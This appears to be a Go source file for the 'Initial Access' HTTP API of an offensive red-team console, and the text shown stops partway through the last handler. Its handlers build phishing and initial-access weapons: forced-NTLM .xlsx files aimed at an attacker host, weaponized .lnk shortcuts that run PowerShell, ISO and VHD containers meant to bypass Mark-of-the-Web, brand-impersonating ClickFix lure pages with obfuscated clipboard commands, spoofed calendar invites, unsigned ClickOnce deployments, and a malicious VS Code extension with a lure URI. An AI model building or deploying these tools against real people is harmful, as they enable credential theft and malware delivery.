package main

// HTTP API for the Initial Access card (Tools ▾ → 🎯 Initial Access). Several
// operator-side capabilities, all LOCAL — nothing is dispatched to a peer and
// nothing egresses from this host:
//
//   - iCalendar invite weaponizer (pkg/icalweapon): build a spoofed meeting
//     REQUEST (.ics / full .eml) that abuses auto-calendar-processing in Outlook
//     and Gmail (T1566.002) to plant a trusted-looking event + clickable link.
//
//   - ExcelCoon weaponizer (pkg/xlsxweapon): build a forced-authentication
//     .xlsx (T1187) that leaks NTLM to an attacker host when a victim opens it.
//     Pure Go, no Office/COM. Returns the workbook bytes (base64) for download.
//   - BITB: Browser-in-the-Browser window builder (pkg/webweapon/bitb*.go), in two
//     modes — a self-contained iframe page and an Apache/Evilginx injection bundle.
//     It replaced the HTML-smuggling endpoint, which RaccDrop already does better.
//
//   - RaccShells / RaccDrop: self-contained offline HTML generators, embedded
//     (go:embed) and served as their own pages under /tools/raccshells and
//     /tools/raccdrop. Those page routes live in graph.go next to /evasion.
//
// This is a web-UI feature over HTTP endpoints — NOT a peer command — so the
// command tripwire / repl / helpLine / peerCommands surfaces do not apply (same
// posture as VersionChecker and the Recon card). Producing the payload is
// recorded in the engagement audit (EventExternalTool, auto-tagged with the
// ExcelCoon TTPs) so it surfaces in the ATT&CK Coverage matrix; the linked
// Attack-Flow preset node covers the "planned" side.

import (
	"encoding/base64"
	"fmt"
	"net/http"
	"strings"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/clickonce"
	"internal/sync-mesh/pkg/icalweapon"
	"internal/sync-mesh/pkg/icoweapon"
	"internal/sync-mesh/pkg/inflate"
	"internal/sync-mesh/pkg/isoweapon"
	"internal/sync-mesh/pkg/lnkweapon"
	"internal/sync-mesh/pkg/vhdweapon"
	"internal/sync-mesh/pkg/vscodeext"
	"internal/sync-mesh/pkg/vscodeext/iameta"
	"internal/sync-mesh/pkg/webweapon"
	"internal/sync-mesh/pkg/xlsxweapon"
)

// GET /api/initaccess/info → capability metadata for the card (modes, TTPs,
// honesty rest-gaps, and which embedded HTML tools are available).
func handleInitAccessInfo(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeErr(w, http.StatusMethodNotAllowed, "GET")
		return
	}
	writeJSON(w, map[string]interface{}{
		"modes":      []string{"smb", "webdav", "http"},
		"techniques": xlsxweapon.Techniques(),
		"restgaps":   xlsxweapon.RestGaps(),
		// Per-tool capability metadata for the additional Initial Access tabs.
		"tools": map[string]interface{}{
			"excelcoon": map[string]interface{}{"techniques": xlsxweapon.Techniques(), "restgaps": xlsxweapon.RestGaps()},
			"lnk":       map[string]interface{}{"techniques": lnkweapon.Techniques(), "restgaps": lnkweapon.RestGaps()},
			"iso":       map[string]interface{}{"techniques": isoweapon.Techniques(), "restgaps": isoweapon.RestGaps()},
			"clickfix":  map[string]interface{}{"techniques": webweapon.ClickFixTechniques(), "restgaps": webweapon.ClickFixRestGaps()},
			"bitb":      map[string]interface{}{"techniques": webweapon.BITBTechniques(), "restgaps": webweapon.BITBRestGaps()},
			"ical":      map[string]interface{}{"techniques": icalweapon.Techniques(), "restgaps": icalweapon.RestGaps()},
			"vhd": map[string]interface{}{
				"techniques": vhdweapon.Techniques(), "restgaps": vhdweapon.RestGaps(),
				// The padding modes travel with the capability, so the card and
				// pkg/inflate cannot disagree about which ones exist.
				"inflateModes": inflate.Modes(),
			},
			"clickonce": map[string]interface{}{
				"techniques": clickonce.Techniques(), "restgaps": clickonce.RestGaps(),
			},
			"vscodeext": map[string]interface{}{
				"techniques": iameta.Techniques(), "restgaps": iameta.RestGaps(),
				// The icon cap travels with the capability, the way
				// maxLogoBytes does for the ClickFix designer: an operator
				// whose PNG is over it should read the number on the card
				// rather than discover it from a 400.
				"maxIconBytes": vscodeext.MaxIconBytes,
			},
		},
	})
}

// POST /api/initaccess/weaponize
//
//	{ mode, host, path?, https?, sheetName?, lureText?, filename?, templateB64? }
//	→ { ok, filename, target, techniques, restgaps, xlsxB64 }
//
// With templateB64 the operator's own .xlsx is weaponized (best-effort Inject);
// without it a fresh decoy workbook is generated. The response carries the
// workbook as base64 so the browser can trigger a download without a temp file.
func handleInitAccessWeaponize(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		Mode        string `json:"mode"`
		Host        string `json:"host"`
		Path        string `json:"path"`
		HTTPS       bool   `json:"https"`
		SheetName   string `json:"sheetName"`
		LureText    string `json:"lureText"`
		Filename    string `json:"filename"`
		TemplateB64 string `json:"templateB64"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	opts := xlsxweapon.Options{
		Mode:      xlsxweapon.Mode(strings.ToLower(strings.TrimSpace(body.Mode))),
		Host:      body.Host,
		Path:      body.Path,
		HTTPS:     body.HTTPS,
		SheetName: body.SheetName,
		LureText:  body.LureText,
	}

	var (
		out []byte
		err error
	)
	if strings.TrimSpace(body.TemplateB64) != "" {
		tmpl, decErr := base64.StdEncoding.DecodeString(strings.TrimSpace(body.TemplateB64))
		if decErr != nil {
			writeErr(w, http.StatusBadRequest, "template is not valid base64: "+decErr.Error())
			return
		}
		out, err = xlsxweapon.Inject(tmpl, opts)
	} else {
		out, err = xlsxweapon.Generate(opts)
	}
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}

	filename := strings.TrimSpace(body.Filename)
	if filename == "" {
		filename = opts.Filename()
	}
	if !strings.HasSuffix(strings.ToLower(filename), ".xlsx") {
		filename += ".xlsx"
	}

	// Engagement audit: record the weaponization (host/path/mode are not secrets;
	// no credential material is involved). Auto-tagged with the ExcelCoon TTPs via
	// the technique mapper (baseMap["excelcoon"]) → shows in the ATT&CK matrix.
	if auditLog != nil {
		label := fmt.Sprintf("excelcoon %s → %s (%s)", opts.Mode, opts.Target(), filename)
		auditLog.Log(audit.EventExternalTool, "", label, fmt.Sprintf("%d bytes", len(out)))
	}
	recordLoudOp("built forced-auth .xlsx (ExcelCoon, T1187) targeting " + opts.Host)

	writeJSON(w, map[string]interface{}{
		"ok":         true,
		"filename":   filename,
		"target":     opts.Target(),
		"techniques": xlsxweapon.Techniques(),
		"restgaps":   xlsxweapon.RestGaps(),
		"xlsxB64":    base64.StdEncoding.EncodeToString(out),
	})
}

// iaAudit records an Initial-Access build in the engagement audit. The label's
// first token is a baseMap key (lnkweapon/isoweapon/clickfix/bitb) so the
// technique mapper auto-tags the event → it surfaces in the ATT&CK matrix. No
// secrets are involved (a produced payload, no credential material).
func iaAudit(tokenLabel, detail string, size int) {
	if auditLog != nil {
		auditLog.Log(audit.EventExternalTool, "", tokenLabel, fmt.Sprintf("%d bytes", size))
	}
	recordLoudOp(detail)
}

// POST /api/initaccess/lnk
//
//	{ target?, args?, workingDir?, iconPath?, iconIndex?, description?,
//	  hidden?, filename?, psCommand?, encode? }
//	→ { ok, filename, summary, techniques, restgaps, dataB64 }
//
// POST /api/initaccess/ico — turn an operator-supplied image into a Windows
// .ico the shortcut can point at.
//
// WHY THIS IS A SEPARATE ARTEFACT AND NOT A FIELD ON THE .lnk. A shortcut
// cannot embed an image: its icon location is a PATH resolved on the victim's
// machine. So this returns a SECOND FILE, and the response says where it has to
// end up — next to the .lnk inside the ISO or VHD, with a relative icon path —
// rather than leaving the operator to discover that a lone .lnk shows no icon.
func handleInitAccessICO(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		ImageB64 string `json:"imageB64"`
		Sizes    []int  `json:"sizes"`
		Name     string `json:"name"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	raw, err := base64.StdEncoding.DecodeString(strings.TrimSpace(body.ImageB64))
	if err != nil || len(raw) == 0 {
		writeErr(w, http.StatusBadRequest, "no image supplied (imageB64)")
		return
	}
	res, err := icoweapon.Convert(raw, body.Sizes)
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	name := strings.TrimSpace(body.Name)
	if name == "" {
		name = "icon.ico"
	}
	if !strings.HasSuffix(strings.ToLower(name), ".ico") {
		name += ".ico"
	}
	// The .ico is an operator-side artefact like the .lnk itself; the audit
	// records that one was built and how big, never the image.
	iaAudit("initaccess.ico", fmt.Sprintf("%s %dx%d -> %v", res.Format,
		res.SourceW, res.SourceH, res.Sizes), len(res.ICO))

	writeJSON(w, map[string]interface{}{
		"ok":      true,
		"name":    name,
		"icoB64":  base64.StdEncoding.EncodeToString(res.ICO),
		"bytes":   len(res.ICO),
		"sizes":   res.Sizes,
		"sourceW": res.SourceW,
		"sourceH": res.SourceH,
		"format":  res.Format,
		// Per-source warnings (upscaled, not square) plus the standing ones.
		"sourceNotes": res.Notes,
		"notes":       icoweapon.Notes(),
		// The value to put in the shortcut's icon field for the container case.
		// Relative on purpose: an absolute path would have to exist on the
		// target, which is the arrangement that usually does not.
		"suggestedIconPath": ".\\" + name,
	})
}

func handleInitAccessLNK(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		Target      string `json:"target"`
		Args        string `json:"args"`
		WorkingDir  string `json:"workingDir"`
		IconPath    string `json:"iconPath"`
		IconIndex   int32  `json:"iconIndex"`
		Description string `json:"description"`
		Hidden      bool   `json:"hidden"`
		Filename    string `json:"filename"`
		PSCommand   string `json:"psCommand"`
		Encode      bool   `json:"encode"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	opts := lnkweapon.Options{
		Target: body.Target, Args: body.Args, WorkingDir: body.WorkingDir,
		IconPath: body.IconPath, IconIndex: body.IconIndex, Description: body.Description,
		Hidden: body.Hidden, Filename: body.Filename, PSCommand: body.PSCommand, Encode: body.Encode,
	}
	out, err := lnkweapon.Generate(opts)
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	filename := opts.ResolveFilename()
	iaAudit("lnkweapon "+opts.Summary(),
		"built weaponized shortcut (.lnk, T1204.002) launching "+opts.Summary(), len(out))
	writeJSON(w, map[string]interface{}{
		"ok":         true,
		"filename":   filename,
		"summary":    opts.Summary(),
		"techniques": lnkweapon.Techniques(),
		"restgaps":   lnkweapon.RestGaps(),
		"dataB64":    base64.StdEncoding.EncodeToString(out),
	})
}

// POST /api/initaccess/iso
//
//	{ label?, filename?, files: [ { name, dataB64 }, ... ] }
//	→ { ok, filename, count, techniques, restgaps, dataB64 }
func handleInitAccessISO(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		Label    string `json:"label"`
		Filename string `json:"filename"`
		Files    []struct {
			Name    string `json:"name"`
			DataB64 string `json:"dataB64"`
		} `json:"files"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	if len(body.Files) == 0 {
		writeErr(w, http.StatusBadRequest, "no files to place in the container")
		return
	}
	entries := make([]isoweapon.Entry, 0, len(body.Files))
	for _, f := range body.Files {
		data, decErr := base64.StdEncoding.DecodeString(strings.TrimSpace(f.DataB64))
		if decErr != nil {
			writeErr(w, http.StatusBadRequest, "file "+f.Name+" is not valid base64: "+decErr.Error())
			return
		}
		entries = append(entries, isoweapon.Entry{Name: f.Name, Data: data})
	}
	out, err := isoweapon.Generate(isoweapon.Options{Label: body.Label, Entries: entries})
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	filename := strings.TrimSpace(body.Filename)
	if filename == "" {
		filename = "delivery.iso"
	}
	if !strings.HasSuffix(strings.ToLower(filename), ".iso") {
		filename += ".iso"
	}
	iaAudit(fmt.Sprintf("isoweapon %d files", len(entries)),
		fmt.Sprintf("built MOTW-bypass ISO container (T1553.005) with %d file(s)", len(entries)), len(out))
	writeJSON(w, map[string]interface{}{
		"ok":         true,
		"filename":   filename,
		"count":      len(entries),
		"techniques": isoweapon.Techniques(),
		"restgaps":   isoweapon.RestGaps(),
		"dataB64":    base64.StdEncoding.EncodeToString(out),
	})
}

// POST /api/initaccess/clickfix
//
//	{ command, os?, brand?, obfuscate?, seed?, title?, heading?, note?, checkLabel?,
//	  buttonLabel?, footer?, accent?, surface?, background?, decoy?, redirect?,
//	  payloadB64?, payloadName?, filename?, preview? }
//	→ { ok, filename, techniques, restgaps, dataB64, command, brands, obfuscations, preview }
//
// PREVIEW MODE is the designer's live canvas. It returns the page with every side
// effect disabled (no clipboard write, no auto-download, no redirect) and does NOT
// write an audit event — a preview is a rendering, not a produced weapon. Only a
// real build is audited.
func handleInitAccessClickFix(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		Command   string `json:"command"`
		OS        string `json:"os"`
		Brand     string `json:"brand"`
		Obfuscate string `json:"obfuscate"`
		Seed      int64  `json:"seed"`

		Title       string `json:"title"`
		Heading     string `json:"heading"`
		Note        string `json:"note"`
		CheckLabel  string `json:"checkLabel"`
		ButtonLabel string `json:"buttonLabel"`
		Footer      string `json:"footer"`
		Accent      string `json:"accent"`
		Surface     string `json:"surface"`
		Background  string `json:"background"`

		Decoy    string `json:"decoy"`
		Redirect string `json:"redirect"`

		// themeMode: "" (native) | light | dark | auto
		ThemeMode string `json:"themeMode"`
		// lang: "" (English) | a code such as "de" | "auto" (follow the victim's
		// navigator.languages). See pkg/webweapon/i18n.go.
		Lang string `json:"lang"`
		// logoB64 replaces the brand mark with an operator-supplied image. Embedded
		// as a data URI so the page stays self-contained; type is sniffed, not
		// trusted from the name.
		LogoB64  string `json:"logoB64"`
		LogoName string `json:"logoName"`

		PayloadB64  string `json:"payloadB64"`
		PayloadName string `json:"payloadName"`

		Filename string `json:"filename"`
		Preview  bool   `json:"preview"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}

	var payload []byte
	if strings.TrimSpace(body.PayloadB64) != "" {
		raw, err := base64.StdEncoding.DecodeString(body.PayloadB64)
		if err != nil {
			writeErr(w, http.StatusBadRequest, "payloadB64: "+err.Error())
			return
		}
		payload = raw
	}

	var logo []byte
	if strings.TrimSpace(body.LogoB64) != "" {
		raw, err := base64.StdEncoding.DecodeString(body.LogoB64)
		if err != nil {
			writeErr(w, http.StatusBadRequest, "logoB64: "+err.Error())
			return
		}
		logo = raw
	}

	opts := webweapon.ClickFixOptions{
		Command:       body.Command,
		OS:            body.OS,
		Brand:         webweapon.Brand(body.Brand),
		Obfuscate:     webweapon.Obfuscation(body.Obfuscate),
		Seed:          body.Seed,
		Title:         body.Title,
		Heading:       body.Heading,
		Note:          body.Note,
		CheckLabel:    body.CheckLabel,
		ButtonLabel:   body.ButtonLabel,
		Footer:        body.Footer,
		Accent:        body.Accent,
		Surface:       body.Surface,
		Background:    body.Background,
		Decoy:         body.Decoy,
		Redirect:      body.Redirect,
		EmbedPayload:  payload,
		EmbedName:     body.PayloadName,
		ThemeMode:     body.ThemeMode,
		Lang:          body.Lang,
		LogoImage:     logo,
		LogoImageName: body.LogoName,
		Preview:       body.Preview,
	}
	out, err := webweapon.ClickFix(opts)
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	filename := ensureSuffix(body.Filename, "verify.html", ".html")

	if !body.Preview {
		// Only a real build is a produced artifact worth auditing. The note records
		// the brand, the obfuscation and whether a binary rode along, because that
		// is what a post-engagement report needs.
		detail := fmt.Sprintf("built ClickFix copy-and-paste lure page (T1204.004) — brand=%s scheme=%s lang=%s obf=%s embed=%dB logo=%dB",
			firstNonEmptyStr(body.Brand, "generic"), firstNonEmptyStr(body.ThemeMode, "native"),
			firstNonEmptyStr(body.Lang, "en"),
			firstNonEmptyStr(body.Obfuscate, "none"), len(payload), len(logo))
		iaAudit("clickfix "+strings.TrimSpace(body.OS), detail, len(out))
	}

	writeJSON(w, map[string]interface{}{
		"ok":         true,
		"preview":    body.Preview,
		"filename":   filename,
		"techniques": webweapon.ClickFixTechniques(),
		"restgaps":   clickFixRestGaps(),
		// command is what the page will place on the clipboard AFTER obfuscation,
		// so the designer can show it next to the preview.
		"command": webweapon.ClickFixCommand(opts),
		"dataB64": base64.StdEncoding.EncodeToString(out),
	})
}

// GET /api/initaccess/clickfix/catalogue → the brand themes and obfuscation
// methods, so the designer does not duplicate the tables in JavaScript.
func handleInitAccessClickFixCatalogue(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeErr(w, http.StatusMethodNotAllowed, "GET")
		return
	}
	writeJSON(w, map[string]interface{}{
		"brands":       webweapon.Brands(),
		"obfuscations": webweapon.Obfuscations(),
		"themeModes":   webweapon.ThemeModes(),
		"languages":    webweapon.Languages(),
		// localeCoverage names, per language, the brands whose OWN localised wording
		// is authored. Everything else falls back to that language's generic
		// verification vocabulary — the designer shows this rather than letting the
		// operator assume every brand is covered everywhere.
		"localeCoverage": webweapon.LocaleCoverage(),
		"maxLogoBytes":   webweapon.MaxLogoBytes,
		"restgaps":       clickFixRestGaps(),
	})
}

// clickFixRestGaps is the full honesty surface of the ClickFix designer: the lure
// itself, the command obfuscation and an uploaded brand image.
func clickFixRestGaps() []string {
	out := webweapon.ClickFixRestGaps()
	out = append(out, webweapon.ObfuscateRestGaps()...)
	out = append(out, webweapon.LogoRestGaps()...)
	return append(out, webweapon.LocaleRestGaps()...)
}

// firstNonEmptyStr is a local helper so the audit note never says "brand=".
func firstNonEmptyStr(a, b string) string {
	if strings.TrimSpace(a) == "" {
		return b
	}
	return a
}

// POST /api/initaccess/ical
//
//	{ organizerCN, organizerEmail, targetCN, targetEmail, summary, description,
//	  startLocal, endLocal, tzid, location, priority, provider, meetingUrl,
//	  disableForwarding, allowResponses, private, categories[], extraAttendees[],
//	  isCancel, sequence, uid?, prodid?, output ("ics"|"eml"), subject?, bodyHtml?,
//	  filename? }
//	→ { ok, filename, techniques, restgaps, dataB64 }
//
// Builds a weaponized meeting invite that abuses auto-calendar-processing in
// Outlook/Gmail (icalweapon). Local only — the .ics/.eml is returned for the
// operator to deliver (e.g. via `spearphish`); nothing egresses from this host.
func handleInitAccessICal(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		OrganizerCN       string                `json:"organizerCN"`
		OrganizerEmail    string                `json:"organizerEmail"`
		TargetCN          string                `json:"targetCN"`
		TargetEmail       string                `json:"targetEmail"`
		Summary           string                `json:"summary"`
		Description       string                `json:"description"`
		StartLocal        string                `json:"startLocal"`
		EndLocal          string                `json:"endLocal"`
		TZID              string                `json:"tzid"`
		Location          string                `json:"location"`
		Priority          int                   `json:"priority"`
		Provider          string                `json:"provider"`
		MeetingURL        string                `json:"meetingUrl"`
		DisableForwarding bool                  `json:"disableForwarding"`
		AllowResponses    bool                  `json:"allowResponses"`
		Private           bool                  `json:"private"`
		Categories        []string              `json:"categories"`
		ExtraAttendees    []icalweapon.Attendee `json:"extraAttendees"`
		IsCancel          bool                  `json:"isCancel"`
		Sequence          int                   `json:"sequence"`
		UID               string                `json:"uid"`
		ProdID            string                `json:"prodid"`
		Output            string                `json:"output"`   // "ics" (default) or "eml"
		Subject           string                `json:"subject"`  // eml only
		BodyHTML          string                `json:"bodyHtml"` // eml only
		Filename          string                `json:"filename"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	opts := icalweapon.Options{
		OrganizerCN: body.OrganizerCN, OrganizerEmail: body.OrganizerEmail,
		TargetCN: body.TargetCN, TargetEmail: body.TargetEmail,
		ExtraAttendees: body.ExtraAttendees,
		Summary:        body.Summary, Description: body.Description,
		StartLocal: body.StartLocal, EndLocal: body.EndLocal, TZID: body.TZID,
		Location: body.Location, Priority: body.Priority,
		Provider:          icalweapon.Provider(strings.ToLower(strings.TrimSpace(body.Provider))),
		MeetingURL:        body.MeetingURL,
		DisableForwarding: body.DisableForwarding, AllowResponses: body.AllowResponses,
		Private: body.Private, Categories: body.Categories,
		IsCancel: body.IsCancel, Sequence: body.Sequence,
		UID: body.UID, ProdID: body.ProdID,
	}

	output := strings.ToLower(strings.TrimSpace(body.Output))
	var (
		out      []byte
		err      error
		suffix   = ".ics"
		fallback = "invite.ics"
	)
	if output == "eml" {
		out, err = opts.BuildEML(body.Subject, body.BodyHTML)
		suffix, fallback = ".eml", "invite.eml"
	} else {
		out, err = opts.Generate()
	}
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}

	filename := ensureSuffix(body.Filename, fallback, suffix)
	iaAudit("icalweapon "+strings.TrimSpace(body.Provider),
		fmt.Sprintf("built weaponized calendar invite (%s, T1566.002) organizer=%s → %s",
			strings.ToUpper(suffix[1:]), opts.OrganizerEmail, opts.TargetEmail), len(out))
	writeJSON(w, map[string]interface{}{
		"ok":         true,
		"filename":   filename,
		"techniques": icalweapon.Techniques(),
		"restgaps":   icalweapon.RestGaps(),
		"dataB64":    base64.StdEncoding.EncodeToString(out),
	})
}

// ensureSuffix returns a trimmed name (or fallback) with the given suffix.
func ensureSuffix(name, fallback, suffix string) string {
	n := strings.TrimSpace(name)
	if n == "" {
		return fallback
	}
	if !strings.HasSuffix(strings.ToLower(n), suffix) {
		n += suffix
	}
	return n
}

// POST /api/initaccess/vhd
//
//	{ label?, sizeMB?, inflateTo?, inflateMode?, filename?, files:[{name,dataB64}] }
//	→ { ok, filename, count, techniques, restgaps, dataB64 }
//
// The sibling of the ISO container, for the gap isoweapon's own rest-gaps name:
// a VHD goes through the Virtual Disk Service rather than the ISO handler, and
// carries a read-write FAT volume instead of a read-only ISO 9660 one.
func handleInitAccessVHD(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		Label       string `json:"label"`
		SizeMB      int64  `json:"sizeMB"`
		InflateTo   string `json:"inflateTo"`
		InflateMode string `json:"inflateMode"`
		Filename    string `json:"filename"`
		Files       []struct {
			Name    string `json:"name"`
			DataB64 string `json:"dataB64"`
		} `json:"files"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	if len(body.Files) == 0 {
		writeErr(w, http.StatusBadRequest, "no files to place in the container")
		return
	}
	entries := make([]vhdweapon.Entry, 0, len(body.Files))
	for _, f := range body.Files {
		data, decErr := base64.StdEncoding.DecodeString(strings.TrimSpace(f.DataB64))
		if decErr != nil {
			writeErr(w, http.StatusBadRequest, "file "+f.Name+" is not valid base64: "+decErr.Error())
			return
		}
		entries = append(entries, vhdweapon.Entry{Name: f.Name, Data: data})
	}
	out, err := vhdweapon.Generate(vhdweapon.Options{
		Label: body.Label, Entries: entries, SizeMB: body.SizeMB,
		InflateTo: body.InflateTo, InflateMode: body.InflateMode,
	})
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	filename := strings.TrimSpace(body.Filename)
	if filename == "" {
		filename = "delivery.vhd"
	}
	if !strings.HasSuffix(strings.ToLower(filename), ".vhd") {
		filename += ".vhd"
	}
	pad := ""
	if strings.TrimSpace(body.InflateTo) != "" {
		pad = fmt.Sprintf(", inflated to %s (%s)", body.InflateTo, firstNonEmptyStr(body.InflateMode, "zero"))
	}
	iaAudit(fmt.Sprintf("vhdweapon %d files", len(entries)),
		fmt.Sprintf("built MOTW-bypass VHD container (T1553.005) with %d file(s)%s", len(entries), pad), len(out))
	writeJSON(w, map[string]interface{}{
		"ok":         true,
		"filename":   filename,
		"count":      len(entries),
		"bytes":      len(out),
		"techniques": vhdweapon.Techniques(),
		"restgaps":   vhdweapon.RestGaps(),
		"dataB64":    base64.StdEncoding.EncodeToString(out),
	})
}

// POST /api/initaccess/clickonce
//
//	{ name, version?, publisher?, product?, deployUrl, admAssembly?, admType?,
//	  files:[{name,dataB64,entryPoint}] }
//	→ { ok, artifacts:[{name,dataB64,note}], techniques, restgaps }
//
// A SPIKE, and the response says so: the manifests are UNSIGNED and whether an
// unsigned ClickOnce deployment installs was not measured from here. The point
// of shipping the generator is that the experiment is one build away.
func handleInitAccessClickOnce(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		Name        string `json:"name"`
		Version     string `json:"version"`
		Publisher   string `json:"publisher"`
		Product     string `json:"product"`
		DeployURL   string `json:"deployUrl"`
		ADMAssembly string `json:"admAssembly"`
		ADMType     string `json:"admType"`
		Files       []struct {
			Name       string `json:"name"`
			DataB64    string `json:"dataB64"`
			EntryPoint bool   `json:"entryPoint"`
		} `json:"files"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	files := make([]clickonce.File, 0, len(body.Files))
	for _, f := range body.Files {
		data, decErr := base64.StdEncoding.DecodeString(strings.TrimSpace(f.DataB64))
		if decErr != nil {
			writeErr(w, http.StatusBadRequest, "file "+f.Name+" is not valid base64: "+decErr.Error())
			return
		}
		files = append(files, clickonce.File{Name: f.Name, Data: data, EntryPoint: f.EntryPoint})
	}
	arts, err := clickonce.Generate(clickonce.Options{
		Name: body.Name, Version: body.Version, Publisher: body.Publisher,
		Product: body.Product, DeployURL: body.DeployURL, Files: files,
		AppDomainManagerAssembly: body.ADMAssembly, AppDomainManagerType: body.ADMType,
	})
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	out := make([]map[string]interface{}, 0, len(arts))
	var total int
	for _, a := range arts {
		total += len(a.Data)
		out = append(out, map[string]interface{}{
			"name": a.Name, "note": a.Note,
			"dataB64": base64.StdEncoding.EncodeToString(a.Data),
		})
	}
	iaAudit(fmt.Sprintf("clickonce %s", body.Name),
		fmt.Sprintf("generated UNSIGNED ClickOnce deployment (T1127.002) with %d artefact(s)", len(arts)), total)
	writeJSON(w, map[string]interface{}{
		"ok":         true,
		"artifacts":  out,
		"techniques": clickonce.Techniques(),
		"restgaps":   clickonce.RestGaps(),
	})
}

// POST /api/initaccess/vscodeext
//
//	{ publisher, name, version, displayName?, description?, engineRange?,
//	  activationEvents?[], payloadCommand, iconB64?, iconName?, filename? }
//	→ { ok, filename, lureUri, id, techniques, restgaps, dataB64 }
//
// Builds a VS Code extension (pkg/vscodeext), packaged as a .vsix, plus the
// vscode://<publisher>.<name> lure URI that prompts the victim to install it.
// UNSIGNED AND UNPUBLISHED — same honest register as handleInitAccessClickOnce
// above: publishing to the real marketplace is the operator's own act on
// their own attribution, never something this console does on their behalf.
// Local only, like every other builder on this card: the .vsix and lure are
// returned for the operator to deliver; nothing is dispatched to a peer and
// nothing egresses from this host.
//
// The response deliberately carries no dirName. The extensions-directory
// name is plan 2's concept — it is what the persistence half drops on disk —
// and on this card it is only used locally, as the default .vsix filename. An
// Initial-Access response advertising a field nothing on this surface reads
// invites a reader to think the two halves share more than they do.
func handleInitAccessVSCodeExt(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		Publisher        string   `json:"publisher"`
		Name             string   `json:"name"`
		Version          string   `json:"version"`
		DisplayName      string   `json:"displayName"`
		Description      string   `json:"description"`
		EngineRange      string   `json:"engineRange"`
		ActivationEvents []string `json:"activationEvents"`
		PayloadCommand   string   `json:"payloadCommand"`
		IconB64          string   `json:"iconB64"`
		IconName         string   `json:"iconName"`
		Filename         string   `json:"filename"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	// vscodeext.Options.Validate() no longer refuses a marker-shaped
	// description (it has to accept one, now that plan 2's apply composes
	// a real marker into it before calling Tree() — see
	// vscodeext.ValidateRawDescription's own doc comment). This path never
	// composes a marker (D6: no Marker field exists here to pass), but an
	// operator's own description could still coincidentally end in a
	// 16-hex-looking token, and this is the one place left that catches
	// it — called explicitly, since the refusal is no longer structural.
	if err := vscodeext.ValidateRawDescription(body.Description); err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	var icon []byte
	if strings.TrimSpace(body.IconB64) != "" {
		raw, decErr := base64.StdEncoding.DecodeString(strings.TrimSpace(body.IconB64))
		if decErr != nil {
			writeErr(w, http.StatusBadRequest, "icon is not valid base64: "+decErr.Error())
			return
		}
		icon = raw
	}
	opts := vscodeext.Options{
		Publisher: body.Publisher, Name: body.Name, Version: body.Version,
		DisplayName: body.DisplayName, Description: body.Description,
		EngineRange: body.EngineRange, ActivationEvents: body.ActivationEvents,
		PayloadCommand: body.PayloadCommand, Icon: icon, IconName: body.IconName,
	}
	out, err := opts.VSIX()
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	id, err := opts.ID()
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	dirName, err := opts.DirName()
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}
	lureURI, err := opts.LureURI()
	if err != nil {
		writeErr(w, http.StatusBadRequest, err.Error())
		return
	}

	// dirName is local to this handler: it is the default filename, nothing
	// more (see this handler's own doc comment for why it is not in the
	// response).
	filename := strings.TrimSpace(body.Filename)
	if filename == "" {
		filename = dirName
	}
